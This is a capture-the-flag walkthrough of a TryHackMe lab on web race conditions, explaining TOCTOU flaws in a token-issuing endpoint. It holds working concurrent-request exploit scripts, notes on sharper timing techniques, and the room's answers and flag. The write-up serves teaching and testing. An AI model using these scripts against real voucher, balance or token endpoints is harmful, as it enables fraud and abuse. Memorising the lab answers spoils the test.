# **Day 12: Last Cookie Standing**
Room: https://tryhackme.com/room/raceconditions-aoc2026-k7m4qz9x2p

**Author:** xG//05t\
**Date:** December 14, 2026\
**Event:** Advent of Cyber 2026 (TryHackMe)

> **Disclaimer:** This walkthrough is for educational purposes only. All activity took place inside the TryHackMe Advent of Cyber 2026 lab environment, against the room's simulated incident review portal.

> **Note:** The target in this walkthrough is `10.64.136.47`, the IP from my session. TryHackMe assigns a fresh IP per deployment, so swap in your own. The only tooling is a short Python script built on `requests` and `concurrent.futures`. Task 1 is the story and Task 3 is the wrap up.

# **The Story**

Christmas in Wareville should be lights, music and last minute shopping. Instead the streets are quiet and the SOC Hall glows in the dark, while suspicious web traffic crosses town like footprints in fresh snow. The attacks looked random at first: hidden pages, broken access controls, odd login attempts, strange requests. As the alerts stacked up, a pattern emerged. The GET Bandits are walking Wareville's web applications endpoint by endpoint.

McSkidy relies on a portal to review suspicious activity reports during the incident. An AI assisted reviewer classifies each report and recommends whether to issue a temporary investigation token. One report, one token. The portal records show otherwise: a single report has produced several valid investigation tokens. The Bandits did not bypass a security check. They beat it on timing, getting the same validation to pass several times before the backend recorded that a token had already gone out.

The room's learning objectives:

1. Explain how race conditions occur when concurrent requests access and modify the same backend state.
2. Identify the sensitive web request responsible for issuing an investigation token.
3. Use a Python script to test an endpoint with concurrent requests and confirm vulnerable behaviour.

# **Summary**

Day 12 is a web race condition room. The portal issues an investigation token for a report through `POST /api/reports/12/issue-token`. The backend is meant to allow exactly one token per report: it checks whether the report already has a token, mints one if not, then records that the token was issued. Those three steps are not atomic. Any request that arrives between the check and the state update sees the report as "no token yet" and passes the same check. Firing ten POST requests at once with a `ThreadPoolExecutor` landed all ten inside that window. The backend issued ten valid tokens for report 12 (`INV-12-G9PHCE` through `INV-12-E4O4NB`), and the room revealed the flag `THM{one_token_too_many}`. The AI classifier only recommends issuance. The flaw sits in the backend's unsynchronised check then act logic.

| Task | Question | Answer |
|---|---|---|
| 2: Race Conditions | What type of vulnerability can happen when multiple requests interact with the same resource at nearly the same time? | `Race condition` |
| 2: Race Conditions | What makes a race condition possible when several requests reach the same resource before the backend updates its state? | `Timing` |
| 2: Race Conditions | How many investigation tokens should one report generate? | `One` |
| 2: Race Conditions | What HTTP method is used to issue the token? | `POST` |
| 2: Race Conditions | Is the AI classifier the root cause of this vulnerability (yea/nay)? | `nay` |
| 2: Race Conditions | What flag is revealed after you generate multiple investigation tokens for the same report? | `THM{one_token_too_many}` |

# **Attack Chain**

```
Identify the one per report action      Issue investigation token for report 12
          |
          v
Isolate the request behind it           POST /api/reports/12/issue-token
          |
          v
Reason about backend state              check token_issued -> mint token -> set token_issued
                                        (three separate steps, no lock)
          |
          v
Fire concurrent requests                ThreadPoolExecutor, 10 workers, 10 POSTs
          |
          v
All ten requests pass the same check    before token_issued flips to true
          |
          v
Multiple valid tokens for one report    THM{one_token_too_many}
```

# **1. Race Conditions and the Check Then Act Window**

A race condition happens when the outcome of an operation depends on the order or timing of concurrent requests that touch the same piece of state. In web applications the classic shape is check then act, also called time of check to time of use (TOCTOU):

1. **Check:** read the current state and decide whether the action is allowed.
2. **Act:** perform the action.
3. **Update:** write the new state so the next check fails.

If the application runs those steps as separate operations with nothing forcing requests to take turns, there is a gap between step 1 and step 3. Every request that reads the state inside that gap sees the old value and gets approved.

An illustrative handler for the token endpoint (not the portal's actual code):

```python
@app.post("/api/reports/<int:report_id>/issue-token")
def issue_token(report_id):
    report = db.get_report(report_id)
    if report.token_issued:                 # check
        return {"error": "token already issued"}, 409

    token = generate_token()                # act
    db.save_token(report_id, token)
    db.mark_token_issued(report_id)         # update, window closes here
    return {"token": token}
```

Two requests interleaving inside that handler:

```
Time   Request A                                Request B
t0     read report 12: token_issued = false
t1                                              read report 12: token_issued = false
t2     check passes, mint token A
t3                                              check passes, mint token B
t4     write token_issued = true
t5                                              write token_issued = true

Result: two valid tokens for one report
```

Request B never broke a rule. It asked the same question as Request A and got the same honest answer, because at `t1` nothing had been written yet. That is why the room's answer to Q2 is timing: the validation logic is correct in isolation and fails only when requests overlap.

**Task 2 Q1:** What type of vulnerability can happen when multiple requests interact with the same resource at nearly the same time? `Race condition`

**Task 2 Q2:** What makes a race condition possible when several requests reach the same resource before the backend updates its state? `Timing`

# **2. The Sensitive Request**

The target for a race condition is any request that changes state and is meant to succeed a limited number of times: redeeming a voucher, withdrawing a balance, voting once, or here, issuing one investigation token per report. The portal's business rule is one token per report.

**Task 2 Q3:** How many investigation tokens should one report generate? `One`

The request behind the portal's token issuance:

```
POST /api/reports/12/issue-token HTTP/1.1
Host: 10.64.136.47
```

| Piece | Meaning |
|---|---|
| `POST` | State changing method. Each successful call mints a token |
| `/api/reports/12` | The report being acted on. Every racing request targets the same report ID so they all hit the same row of state |
| `/issue-token` | The one per report action |

No request body or extra headers are needed. Every request is identical, which makes it easy to fire many copies at once.

**Task 2 Q4:** What HTTP method is used to issue the token? `POST`

# **3. Racing the Endpoint**

Sent one at a time, the first request is meant to get the token and every later one is meant to be rejected, because by then the state is updated. The requests need to arrive together so several of them land between the check and the update.

No environment setup was needed. `requests` was already installed on the Kali box, so the script ran as is.

The script, saved as `race_condition.py`:

```python
import concurrent.futures
import requests

URL = "http://10.64.136.47/api/reports/12/issue-token"

def issue_token():
    response = requests.post(URL)
    return response.json()

with concurrent.futures.ThreadPoolExecutor(max_workers=10) as executor:
    results = list(executor.map(lambda _: issue_token(), range(10)))

for result in results:
    print(result)
```

| Piece | Job |
|---|---|
| `URL` | The token issuing endpoint for report 12 |
| `issue_token()` | Sends one bare `POST` and returns the parsed JSON response |
| `ThreadPoolExecutor(max_workers=10)` | Ten worker threads, so ten requests are in flight at the same time instead of one after another |
| `executor.map(lambda _: issue_token(), range(10))` | Submits ten calls. `range(10)` only sets the count, the lambda discards the value |
| `list(...)` | Waits for all ten to finish and collects the responses in submission order |
| `for result in results` | Prints each response so duplicate tokens are visible side by side |

Run it:

```
python3 race_condition.py
{'ai_risk': 'High', 'message': 'Investigation token issued.', 'status': 'success', 'token': 'INV-12-G9PHCE'}
{'ai_risk': 'High', 'message': 'Investigation token issued.', 'status': 'success', 'token': 'INV-12-YDN9R2'}
{'ai_risk': 'High', 'message': 'Investigation token issued.', 'status': 'success', 'token': 'INV-12-OIJEHQ'}
{'ai_risk': 'High', 'message': 'Investigation token issued.', 'status': 'success', 'token': 'INV-12-KLJUGB'}
{'ai_risk': 'High', 'message': 'Investigation token issued.', 'status': 'success', 'token': 'INV-12-E8MGPX'}
{'ai_risk': 'High', 'message': 'Investigation token issued.', 'status': 'success', 'token': 'INV-12-NW2DDH'}
{'ai_risk': 'High', 'message': 'Investigation token issued.', 'status': 'success', 'token': 'INV-12-AWUAFX'}
{'ai_risk': 'High', 'message': 'Investigation token issued.', 'status': 'success', 'token': 'INV-12-CTGYCN'}
{'ai_risk': 'High', 'message': 'Investigation token issued.', 'status': 'success', 'token': 'INV-12-PGT6EL'}
{'ai_risk': 'High', 'message': 'Investigation token issued.', 'status': 'success', 'token': 'INV-12-E4O4NB'}
```

| Field | Value | Meaning |
|---|---|---|
| `status` | `success` on all ten | Every request passed the one per report check |
| `message` | `Investigation token issued.` | The backend minted a token each time |
| `token` | Ten distinct values, all prefixed `INV-12-` | Ten valid tokens bound to report 12 |
| `ai_risk` | `High` on all ten | The classifier's rating of the report. It is identical on every response and says nothing about tokens already issued |

The rule allowed one token. The race got ten out of ten: every request read the report's state before any of them wrote it back, so not a single request was rejected. With duplicate tokens issued for report 12, the room revealed the flag. The JSON responses do not carry it themselves.

**Task 2 Q6:** What flag is revealed after you generate multiple investigation tokens for the same report? `THM{one_token_too_many}`

## **3.1 Tightening the Race Window**

This section goes beyond the room and was not run against the portal. The portal's window was wide enough that the plain thread pool went ten for ten. The thread pool starts workers in quick succession but not at the same instant, and each request does its own TCP handshake. Against a backend with a narrow window, that jitter is enough to miss. Three ways to line the requests up more tightly:

| Technique | How it works |
|---|---|
| `threading.Barrier` | Every thread blocks at the barrier until all have arrived, then they release together. Cuts thread start jitter, but connection setup still happens after the release |
| Last byte sync (HTTP/1.1) | Open all connections and send every request except its final byte, then send the final bytes together. The server cannot process any request until it has the last byte |
| Single packet attack (HTTP/2) | Multiplex 20 to 30 requests over one connection and flush them in a single TCP packet, so they reach the server at the same moment. Burp Repeater's "Send group in parallel" and Turbo Intruder's `race-single-packet-attack.py` template both do this. Does not work over HTTP/1, where Repeater falls back to last byte sync |

A barrier version of the room's script:

```python
import concurrent.futures
import threading
import requests

URL = "http://10.64.136.47/api/reports/12/issue-token"
N = 20
barrier = threading.Barrier(N)

def issue_token(i):
    barrier.wait()
    r = requests.post(URL, timeout=10)
    return i, r.status_code, r.text

with concurrent.futures.ThreadPoolExecutor(max_workers=N) as executor:
    results = list(executor.map(issue_token, range(N)))

for i, code, body in results:
    print(i, code, body)
```

Printing the status code and raw body instead of calling `.json()` keeps the script from crashing if the server returns an error page under load, and makes it easy to count how many requests got a token versus a rejection.

# **4. The AI Classifier Is Not the Root Cause**

The portal's AI reviewer classifies each report and recommends whether a token should be issued. It is easy to point at the AI when a report ends up with extra tokens, but the run shows what the classifier does: it rated report 12 `High` on all ten responses. That rating is consistent across every request. It says nothing about whether a token already exists. The duplicate tokens come from the backend running the issuance check and the state update as separate, unlocked steps. Ten simultaneous `POST` requests reach that logic directly, and the classifier's recommendation has no bearing on how many of them pass the check.

**Task 2 Q5:** Is the AI classifier the root cause of this vulnerability (yea/nay)? `nay`

The room's closing point in Task 3 is the same: an AI can recommend an action, but the backend has to enforce the rule consistently, including when requests arrive at the same time.

# **5. Findings**

| Finding | Value | Source |
|---|---|---|
| Target | Wareville incident review portal | Room, Task 2 |
| Host | `10.64.136.47` | Task 2 script |
| Vulnerable endpoint | `POST /api/reports/12/issue-token` | Task 2 script |
| Vulnerability | Race condition (TOCTOU) in token issuance | Task 2 |
| Business rule | One investigation token per report | Task 2 Q3 |
| Root cause | Check, mint and state update run as separate steps with no lock or atomic write | Backend behaviour under concurrent load |
| Not the root cause | AI classifier, which only recommends issuance | Task 2 Q5 |
| Exploit | Ten concurrent `POST` requests via `ThreadPoolExecutor(max_workers=10)` | Task 2 script |
| Result | 10 of 10 requests returned `success`, ten distinct tokens for report 12 | Script output |
| Tokens issued | `INV-12-G9PHCE`, `INV-12-YDN9R2`, `INV-12-OIJEHQ`, `INV-12-KLJUGB`, `INV-12-E8MGPX`, `INV-12-NW2DDH`, `INV-12-AWUAFX`, `INV-12-CTGYCN`, `INV-12-PGT6EL`, `INV-12-E4O4NB` | Script output |
| AI rating | `ai_risk: High` on every response | Script output |
| Flag | `THM{one_token_too_many}` | Task 2 Q6 |

# **Epilogue**

No payload, no injection, no stolen credentials. Ten identical requests sent at the same moment, and a rule that held for every one of them individually let all ten through together. The GET Bandits did not break the portal's check, they outran it. One report, one token was the rule, and only the last cookie standing should have made it out of the jar.
